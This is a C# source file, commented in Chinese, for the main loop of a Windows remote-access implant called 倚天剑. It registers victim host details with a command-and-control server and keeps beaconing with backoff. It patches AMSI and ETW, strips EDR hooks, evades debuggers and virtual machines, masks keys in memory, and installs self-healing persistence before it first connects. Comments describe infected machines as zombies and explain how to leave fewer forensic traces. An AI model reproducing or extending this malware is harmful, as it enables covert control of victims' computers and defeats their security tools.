// 倚天剑 C# 原生植入体：传输与执行主体。
//
// 体积：.NET Framework 4.0 自带 csc.exe 编译，产物 20~40KB，目标机只需
// .NET 2.0+（Win7 起预装），零安装依赖。
// 传输：TCP 长连接 + HTTP 轮询，与 Python 服务端共用握手/分帧/加密，
// 服务端不感知对端语言。
// 命令集与 agent.py 对齐，切换植入体类型不用改操作习惯。
// 语言版本：csc 4.0 只到 C# 5，禁用 async/await、字符串插值、nameof、
// 表达式体成员。

using System;
using System.Collections;
using System.Collections.Generic;
using System.Diagnostics;
using System.Drawing;
using System.Drawing.Imaging;
using System.IO;
using System.Net;
using System.Net.Sockets;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;
using Microsoft.Win32;

namespace Yj
{
    // 配置类 Cfg 由 cs_builder.py 在编译前生成（YjConfig.cs），
    // 保证每个植入体把 host / 公钥 / build_id 等常量编译进 IL 常量池，
    // 而不是运行时从外部文件读取，少一个落盘文件就少一处取证线索。


    // ================================================================ 主体（partial 主文件） ==
    public partial class Agent
    {
        public Transport Tr;
        public Executor Ex = new Executor();

        // Running 是进程级开关：只有 kill / selfdestruct 才允许置 false。
        //
        // 它不能兼任「本连接是否存活」。读循环一断就写 Running = false，而外层
        // 重连循环的条件也是 while (Running)，服务端一重启（RST 断连）读线程把
        // Running 置 false，外层 while 立刻退出，Backoff() + Tr.Connect() 走不到，
        // 进程直接结束，表现是服务端重启一次、全部肉鸡一起掉线且永不回来。
        //
        // 拆成两个：Running 只管进程，SessionAlive 只管本条连接。
        public volatile bool Running = true;
        public volatile bool SessionAlive = true;

        // 连续重连失败次数，用于指数退避（见 Backoff）。
        int FailStreak = 0;

        // 最近一次心跳成功写出的时刻（UTC 墙钟，单位 = DateTime.Ticks）。
        // 心跳看门狗只认这个值，不认 SessionAlive：后者在主循环卡死（写缓冲满
        // / 等 Xz 锁 / 进程被内核挂起）时依然是 true，正是「62 分钟静默但本地
        // 以为在线」的成因。
        //
        // 不能用 Environment.TickCount 或 Stopwatch(QPC)：两者都是系统运行
        // 时长，Windows 在 S3 / S0ix 休眠期间不累计，合盖 4 小时唤醒后只前进
        // 几秒，看门狗算出的 idle 是几秒，认为心跳正常不断链，而那条 TCP 早已
        // 被 NAT 表项回收、Wi-Fi 重连后源地址变更而失效。
        // 也不能用 Stopwatch + 事件：需要消息循环或隐藏窗口，引入新的暴露面。
        //
        // DateTime.UtcNow 在休眠期间照常流逝，唤醒后立刻算出真实的 4 小时。
        // 副作用：系统时间往前调会算出负数（判为未超时，安全），往后调会误判
        // 一次断链，可接受。
        //
        // volatile：主循环写、心跳线程读。long 在 32 位进程上不是原子读，
        // 用 Interlocked 读写保证不撕裂。
        long LastBeatTicks = 0;

        /// <summary>把「最近一次成功心跳时刻」推到当前墙钟。</summary>
        void TouchBeat()
        {
            Interlocked.Exchange(ref LastBeatTicks, DateTime.UtcNow.Ticks);
        }

        /// <summary>距上次成功心跳的真实秒数（墙钟口径，含休眠时间）。</summary>
        double IdleSeconds()
        {
            long last = Interlocked.Read(ref LastBeatTicks);
            if (last == 0) return 0;
            return (DateTime.UtcNow.Ticks - last) / (double)TimeSpan.TicksPerSecond;
        }

        // 连接代际号：每进一次 SessionLoop 自增。
        //
        // 心跳看门狗每条连接一个线程，每 10 秒醒一次。重连时旧连接的看门狗
        // 可能正卡在 Thread.Sleep(10000) 里，醒来时新连接早已建好，若它无脑
        // 执行「SessionAlive = false; tcp.Close()」，掐死的是新连接。
        // 表现是「重连成功 → 10 秒内又断 → 再重连 → 再断」，控制台里那台机器
        // 一直在闪。所有看门狗动作都必须先比对这个代际号。
        //
        // volatile：SessionLoop 自增、读线程与心跳线程读。
        volatile int SessionGen = 0;

        // 上一条传输登记进 sleep-mask 保护区的密钥引用。
        // 重连时按引用注销，避免 _sec 只增不删（见 EvasionDeep.Xd 的注释）。
        byte[][] OldKeys = new byte[0][];
        public int Sleep = Cfg.Sleep;
        public int Jitter = Cfg.Jitter;

        // 可中断的心跳等待门。
        //
        // Thread.Sleep(Math.Max(1, Sleep) * 1000) 在进入睡眠的那一刻间隔就已
        // 固化，CmdSleep 只改字段、无法唤醒正在睡的线程。操作员在 sleep=3600
        // 的会话上下发 sleep 5，应答「已生效」，实际仍要等满 3600 秒才发下一帧
        // PING，期间服务端心跳超时判掉线，操作员以为命令没生效、反复重试。
        // WaitOne 之后 CmdSleep 写字段 + Set() 即可立刻唤醒重算间隔。
        public readonly System.Threading.AutoResetEvent SleepGate =
            new System.Threading.AutoResetEvent(false);

        public Agent()
        {
            // Executor 的 sleep 命令需要回写本实例的间隔字段
            Ex.Owner = this;
            InitRuntime();
        }

        // internal 而非 private：Executor.AutoReside 要用它记录自动驻留的结果，
        // 否则「自动隐藏没生效」在 debug 日志里看不到任何线索。
        internal static void Log(string s)
        {
            if (!Cfg.Debug) return;
            // 必须加锁 + 重试。
            // File.AppendAllText 走 FileShare.Read，两个线程同时写直接抛
            // IOException（文件被占用）。吞掉这个异常，越在多线程同时出事的现场
            // （reader 死、任务线程死、主循环重连），越会把最关键的几行日志丢掉，
            // 日志里只剩先到的零星几条。
            string line = DateTime.Now.ToString("HH:mm:ss ") + s + "\r\n";
            string path = Path.Combine(Path.GetTempPath(), "yj_cs.log");
            lock (_logLock)
            {
                for (int attempt = 0; attempt < 3; attempt++)
                {
                    try { File.AppendAllText(path, line); return; }
                    catch (Exception) { Thread.Sleep(15); }
                }
            }
        }

        static readonly object _logLock = new object();

        Transport MakeTransport(Endpoint ep)
        {
            if (ep.Transport == "http" || ep.Transport == "https") return new HttpTransport(ep);
            return new TcpTransport(ep);
        }

        Dictionary<string, object> RegisterBody()
        {
            var d = new Dictionary<string, object>();
            d["hostname"] = Environment.MachineName;
            d["username"] = Util.UserName();
            d["os"] = "Windows";
            d["arch"] = Environment.Is64BitProcess ? "AMD64" : "x86";
            d["pid"] = (long)Process.GetCurrentProcess().Id;
            d["sleep"] = (long)Sleep;
            d["jitter"] = (long)Jitter;
            d["parent"] = "";
            d["ver"] = Cfg.Ver;
            d["runtime"] = ".NET " + Environment.Version;
            d["lang"] = "cs";
            // 握手 HELLO 里已经带过一次，这里再报一次是兜底：
            // HTTP/DNS 的握手与 REGISTER 是两个独立请求，中间服务端可能
            // 重启过，内存里的会话是新建的、host_uid 为空。载荷在注册包里
            // 再报一次，服务端就能补齐，重启前后会话 id 派生规则才一致。
            d["host_uid"] = Util.HostUidHex();
            Dictionary<string, object> extra = RegisterExtras();
            foreach (KeyValuePair<string, object> kv in extra) d[kv.Key] = kv.Value;
            return d;
        }

        public void Run()
        {
            if (IsExpired()) return;

            // F3 启动随机延迟：在首次对外动作之前可中断地等待。
            double startup = CurrentRhythm.StartupDelay();
            if (startup > 0)
            {
                Log("startup delay: " + startup.ToString("0.###") + "s");
                WaitRuntime(startup);
                if (!Running || IsExpired()) return;
            }

            // 先把自身路径钉死：ADump() 会清零镜像头，之后
            // Process.MainModule 就再也读不到路径，hide / persist /
            // selfdestruct 会拿到空串静默失效。缓存一次，后面全部走缓存。
            try { if (Executor.SelfCached.Length == 0) Executor.SelfCached = Util.SelfPath(); }
            catch (Exception) { }

            // ---- 对抗层：先自保，再干活 ----
            // 顺序有讲究：QuietErrors 要在任何可能失败的调用之前，
            // 否则崩一次就弹窗；HideThread 要在回连前，
            // 否则调试器能顺着网络线程回溯到主流程。
            Evasion.QErr();
            Evasion.HThr();
            if (Cfg.Evasion)
            {
                // 先把命中项写进日志，否则「被门禁拦下」是一句无信息的话。
                // 现场无法判断是调试器、虚拟机还是父进程触发的。
                try
                {
                    System.Collections.Generic.List<string> pre = Evasion.Scan();
                    if (pre.Count > 0)
                        Log("evasion scan hits: " + string.Join(" | ", pre.ToArray()));
                }
                catch (Exception) { }
                if (!Evasion.Gate(Cfg.EvasionStrict))
                {
                    Log("evasion gate: blocked");
                    return;
                }
                Log("evasion gate: passed");
            }
            // AMSI/ETW 补丁无条件打（不需要管理员，纯进程内内存写），
            // 代价几乎为零，不打白不打。
            try { Log("amsi: " + Evasion.PatchG().Replace("\r\n", " | ")); }
            catch (Exception) { }

            // 驻留放在回连之前：即使目标机断网、C2 不可达，
            // 隐藏迁移与自启动也已经完成，下次开机小马仍在。
            // 反过来放（先回连再驻留）会出现「断网环境下跑一次什么也没留下」。
            Ex.AutoReside();

            // 持久化看护：启动项 / 启动目录副本被清理工具摘掉后自动补装。
            // 必须放在 AutoReside 之后（此时驻留点已经建好，看护才有东西可查），
            // 且必须在回连循环之前（断网环境下也要能自愈）。
            Ex.StartResidencyGuard();

            // 全自动行动：对抗 / 驻留叠加 / 杀软对策 / 反取证，一次跑完。
            // 独立后台线程，不阻塞回连，操作员连上时这些动作已经在进行或完成。
            // AutoReside 可能已经 Exit（迁移到隐藏目录后拉起副本），
            // 所以它必须排在这一行之前。
            Ex.AutoOps();
            StartMeshDiscovery();

            string retryId = null;
            while (Running)
            {
                if (IsExpired()) { Running = false; break; }
                EndpointSlot slot = null;
                if (retryId != null)
                {
                    slot = EpPool.Find(retryId);
                    retryId = null;
                }
                if (slot == null) slot = EpPool.Select();
                if (slot == null)
                {
                    // 全部端点都在冷却：睡到最早解冻时刻（带 0–20% 抖动）。
                    double wait = EpPool.WaitSeconds();
                    double jitter = 1.0;
                    lock (_jitterRng) jitter += _jitterRng.NextDouble() * 0.2;
                    SetLastDelay(wait * jitter);
                    Log("endpoints: all cooling, wait " + (wait * jitter).ToString("0.0") + "s");
                    WaitRuntime(wait * jitter);
                    continue;
                }
                ForceReconnect = false;
                Endpoint ep = slot.Cfg.Clone();
                _curEndpoint = ep;
                string epId = ep.Id;
                bool linked = false;
                try
                {
                    // 重连前先注销上一条传输的密钥登记，避免 _sec 只增不删。
                    // 必须在 Tr 被替换之前做，Xd 按引用比对，换掉之后就找不到了。
                    try { EvasionDeep.Xd(OldKeys); } catch (Exception) { }
                    Tr = MakeTransport(ep);
                    TcpTransport tcpTr = Tr as TcpTransport;
                    if (tcpTr != null)
                        tcpTr.SetReadTimeoutSeconds(ReadTimeoutSeconds(CurrentRhythm.MaxDelayBoundSeconds()));
                    Tr.Connect();
                    linked = true;
                    FailStreak = 0;
                    EpPool.Success(epId);
                    StartMeshRelay();
                    Log("connected via " + Tr.Name + " endpoint=" + epId +
                        " (" + ep.Host + ":" + ep.Port + ")");
                    // 连接建立后把会话密钥登记进 sleep mask 保护范围
                    try { OldKeys = EvasionDeep.Xp(Tr); } catch (Exception) { }
                    // 每次重连都重新剥 hook，EDR 可能在断线期间重新注入。
                    // 顺序：UHook 把磁盘上的干净 .text 整段盖回内存，会把打过的
                    // ETW / 断调试附加补丁一起冲掉，后面必须紧跟一次 PatchNt()。
                    //
                    // 两个调用的返回值必须进日志。丢掉返回值的话，.text 还原失败、
                    // 目标区间无效、VirtualProtect 失败这些会让进程几秒内静默崩掉
                    // 的错误，日志里一个字都看不到。
                    try
                    {
                        string uh = Evasion.UHook();
                        Log("unhook: " + uh);
                    }
                    catch (Exception ex) { Log("unhook 抛出: " + ex.GetType().Name); }
                    try
                    {
                        string pn = Evasion.PatchNt();
                        Log("ntpatch: " + pn);
                    }
                    catch (Exception ex) { Log("ntpatch 抛出: " + ex.GetType().Name); }
                    // TCP 是全双工长连接：服务端只在 REGISTER/POLL 时下发，
                    // 不存在「发一帧再等一帧」的 beacon 语义。beacon 配置落到
                    // TCP 时也走 SessionLoop，否则永远收不到 REGISTER_ACK/任务。
                    if (Tr is TcpTransport)
                        SessionLoop();
                    else
                        BeaconLoop();
                }
                catch (Exception ex)
                {
                    Log("run: " + ex.GetType().Name + ": " + ex.Message);
                }
                finally
                {
                    try { if (Tr != null) Tr.Close(); } catch (Exception) { }
                    try { CloseMeshRelayChildren(); } catch (Exception) { }
                    try { CloseAllDesks(); } catch (Exception) { }
                    // F4：连接生命周期结束即结束终端子进程树，避免重连后
                    // 旧流继续往新通道写或遗留孤儿 shell。
                    try { TerminateAllTerms(); } catch (Exception) { }
                    bool forced = ForceReconnect;
                    if (linked)
                    {
                        // 正常断线：先记一次失败，按旧退避重试同一端点一次；
                        // 重试连不上（Failure 累加到 2）就切下一个端点。
                        if (Running && !forced && !IsExpired())
                        {
                            int fc = EpPool.Failure(epId);
                            if (fc <= 1)
                            {
                                Backoff();
                                if (Running && !ForceReconnect && !IsExpired()) retryId = epId;
                            }
                            else
                            {
                                ShortJitterWait();
                            }
                        }
                    }
                    else if (!forced && Running)
                    {
                        int fc = EpPool.Failure(epId);
                        Log("endpoint failed: " + epId + " (fail=" + fc + ")");
                        // 连不上时只做 0.5–2s 短抖动静默切下一个；全部冷却由
                        // 循环顶部的 WaitSeconds 统一等待，不会打满 CPU/网络。
                        ShortJitterWait();
                    }
                }
            }
        }

        void Backoff()
        {
            // 指数退避 + 抖动。
            //
            // 固定间隔时服务端重启会让全部肉鸡在同一秒重连，listen backlog 被
            // 瞬间打满，一部分连接被内核丢弃，那些肉鸡下一次又要等满一个间隔，
            // 重连呈「一波一波」，永远有一部分回不来。
            // 上限 5 分钟：服务端长时间不可达时不必每 30 秒敲一次，
            // 那本身就是很响的网络特征。
            int b = Math.Max(1, Sleep);
            int cap = Math.Min(b * 10, 300);
            int wait = Math.Min(b * (1 << Math.Min(FailStreak, 4)), cap);
            var r = new Random();
            double j = r.NextDouble() * (Math.Max(0, Math.Min(90, Jitter)) / 100.0);
            int ms = (int)(wait * (1 + j) * 1000);
            Log("backoff: " + (ms / 1000) + "s (fail=" + FailStreak + ")");
            // 用 WaitOne 而不是 Thread.Sleep：kill 能让它立刻醒。
            SleepGate.WaitOne(ms, false);
        }

        // ---------------------------------------------------- session 模式 --
        void SessionLoop()
        {
            var tcp = (TcpTransport)Tr;
            SessionAlive = true;
            TouchBeat();
            int myGen = ++SessionGen;      // 本次连接的代际号，看门狗只认它
            tcp.SendFrame(Proto.Envelope(Proto.MSG_REGISTER, RegisterBody(), 0));
            XferOnConnected();

            var reader = Evasion.Bg(delegate ()
            {
                tcp.ReadLoop(delegate (Dictionary<string, object> env) { HandleEnv(env); });
                // 只置「本连接已断」，绝不碰 Running。
                // 置 Running 会让外层重连循环一起退出（见字段声明处注释）。
                // 代际判断同理：旧连接的读线程退出时，新连接可能已经在跑，
                // 此时无条件置死会掐死刚建好的新会话。
                if (myGen == SessionGen) SessionAlive = false;
                // 读线程退出后叫醒心跳循环，让它立刻看到 SessionAlive=false
                // 并跳出，而不是傻等到下一个（可能是 3600 秒的）心跳周期。
                try { SleepGate.Set(); } catch (Exception) { }
            }, "yj-rd");
            reader.IsBackground = true;
            reader.Start();

            // 心跳看门狗。
            //
            // 现场事故：目标机 01:57 上线，02:59 被服务端判死，中间 62 分钟一个
            // 帧都没发出去，而进程没死、socket 还是 ESTABLISHED。根因是主循环
            // 以为自己在发心跳，实际卡在某个阻塞调用里：
            //   * Stream.Write 卡在满的发送缓冲（对端不读 / NAT 黑洞）
            //   * 等 EvasionDeep.Xz（sleep mask 或长任务持锁）
            //   * 目标机合盖进入 S0ix，整个进程被内核挂起
            // 这三种情况下 SessionAlive 一直是 true，主循环永远走不到重连。
            // 所以需要一个只依赖时钟的判据：超过 3 个周期 + 60 秒没刷新就掀掉
            // 这条连接，宁可重连一次也不假装在线。
            var beat = Evasion.Bg(delegate ()
            {
                while (Running && SessionAlive)
                {
                    Thread.Sleep(10000);
                    if (!Running || !SessionAlive) break;
                    if (myGen != SessionGen) break;   // 换代了，本线程使命结束
                    if (!reader.IsAlive) break;      // 读线程已退，主循环会自己看到
                    // sleep mask 期间整条连接是「合法静默」，不参与判死。
                    // 同时把心跳时间戳一起推到当前时刻：掩码结束的瞬间主循环还
                    // 卡在等 Xz 锁上（SendFrame 要先拿锁加密），这个空窗只有
                    // 毫秒级，但看门狗恰好在这个窗口醒来就会误判成心跳停滞并
                    // 强制断链。
                    if (EvasionDeep.MaskUntil != 0)
                    {
                        TouchBeat();
                        continue;
                    }
                    // 墙钟口径：休眠期间照常流逝，唤醒后立刻得到真实停滞时长。
                    // 这也顺带修掉了「休眠 4 小时 → TickCount 只走几秒 →
                    // 看门狗认为正常 → 死连接永远不断」那个不上线的根因。
                    double idle = IdleSeconds();
                    // 判活阈值覆盖最近一次节律延迟（含空闲退避/非活跃时段），
                    // 不再用固定 Sleep*3+60 误杀合法长睡。
                    double eff = Math.Max(1.0, Math.Max((double)Sleep, GetLastDelay()));
                    double limit = (eff * 3 + 60);
                    if (idle > limit)
                    {
                        if (myGen != SessionGen) break;   // 判死前最后确认一次
                        Log("watchdog: 心跳停滞 " + (int)idle + "s，强制断链重连");
                        SessionAlive = false;
                        try { tcp.Close(); } catch (Exception) { }
                        try { SleepGate.Set(); } catch (Exception) { }
                        break;
                    }
                }
            }, "yj-hb");
            beat.IsBackground = true;
            beat.Start();

            while (Running && SessionAlive && myGen == SessionGen && !ForceReconnect)
            {
                if (IsExpired()) { Running = false; break; }
                int idle = SessionIdle();
                Rhythm r = CurrentRhythm;
                double delay = r.NextDelay(idle);
                SetLastDelay(delay);
                // 读超时跟随节律上限，避免 idle_backoff/非活跃时段的
                // 长等待被 Stream.Read 的 900s 硬上限误杀。
                tcp.SetReadTimeoutSeconds(ReadTimeoutSeconds(r.MaxDelayBoundSeconds()));
                WaitRuntime(delay);
                if (!Running || !SessionAlive) break;
                if (myGen != SessionGen) break;
                if (ForceReconnect) break;
                if (IsExpired()) { Running = false; break; }
                try
                {
                    double next = CurrentRhythm.NextDelay(GetIdle());
                    SetLastDelay(next);
                    var b = new Dictionary<string, object>();
                    b["ts"] = (long)(DateTime.UtcNow - new DateTime(1970, 1, 1)).TotalSeconds;
                    b["next"] = Math.Round(next, 3);
                    tcp.SendFrame(Proto.Envelope(Proto.MSG_PING, b, 0));
                    TouchBeat();
                }
                catch (Exception) { break; }
            }
            // 注意：这里也不置 Running = false。
            // 本函数返回后由 Run() 的 while (Running) 决定是否重连。
            // 只有仍是本代时才置死，否则会把下一代刚建好的连接标死。
            if (myGen == SessionGen) SessionAlive = false;
        }

        // ----------------------------------------------------- beacon 模式 --
        void BeaconLoop()
        {
            SessionAlive = true;
            var envs = Tr.Roundtrip(Proto.Envelope(Proto.MSG_REGISTER, RegisterBody(), 0));
            foreach (var e in envs) HandleEnv(e);

            while (Running)
            {
                if (IsExpired()) { Running = false; return; }
                if (ForceReconnect) return;
                int idle = GetIdle();
                Rhythm r = CurrentRhythm;
                double delay = r.NextDelay(idle);
                SetLastDelay(delay);
                WaitRuntime(delay);
                if (!Running) return;
                if (IsExpired()) { Running = false; return; }
                if (ForceReconnect) return;
                double next = CurrentRhythm.NextDelay(GetIdle());
                SetLastDelay(next);
                var b = new Dictionary<string, object>();
                b["ts"] = (long)(DateTime.UtcNow - new DateTime(1970, 1, 1)).TotalSeconds;
                b["next"] = Math.Round(next, 3);
                List<Dictionary<string, object>> got;
                try { got = Tr.Roundtrip(Proto.Envelope(Proto.MSG_POLL, b, 0)); }
                catch (Exception ex)
                {
                    // 轮询失败只结束本轮连接，不结束进程，由 Run() 重连。
                    Log("poll: " + ex.GetType().Name + ": " + ex.Message);
                    SessionAlive = false;
                    return;
                }
                bool gotTask = false;
                foreach (var e in got)
                {
                    object tv;
                    if (e.TryGetValue("t", out tv) && Convert.ToInt32(tv) == Proto.MSG_TASK)
                    {
                        gotTask = true;
                        break;
                    }
                }
                if (gotTask) ResetActivity();
                else SetIdle(idle + 1);
                foreach (var e in got) HandleEnv(e);
            }
        }

        double JitteredSleep()
        {
            int b = Math.Max(1, Sleep);
            var r = new Random();
            return b * (1 + r.NextDouble() * (Math.Max(0, Math.Min(90, Jitter)) / 100.0));
        }

        // --------------------------------------------------------- 信封处理 --
    }
}
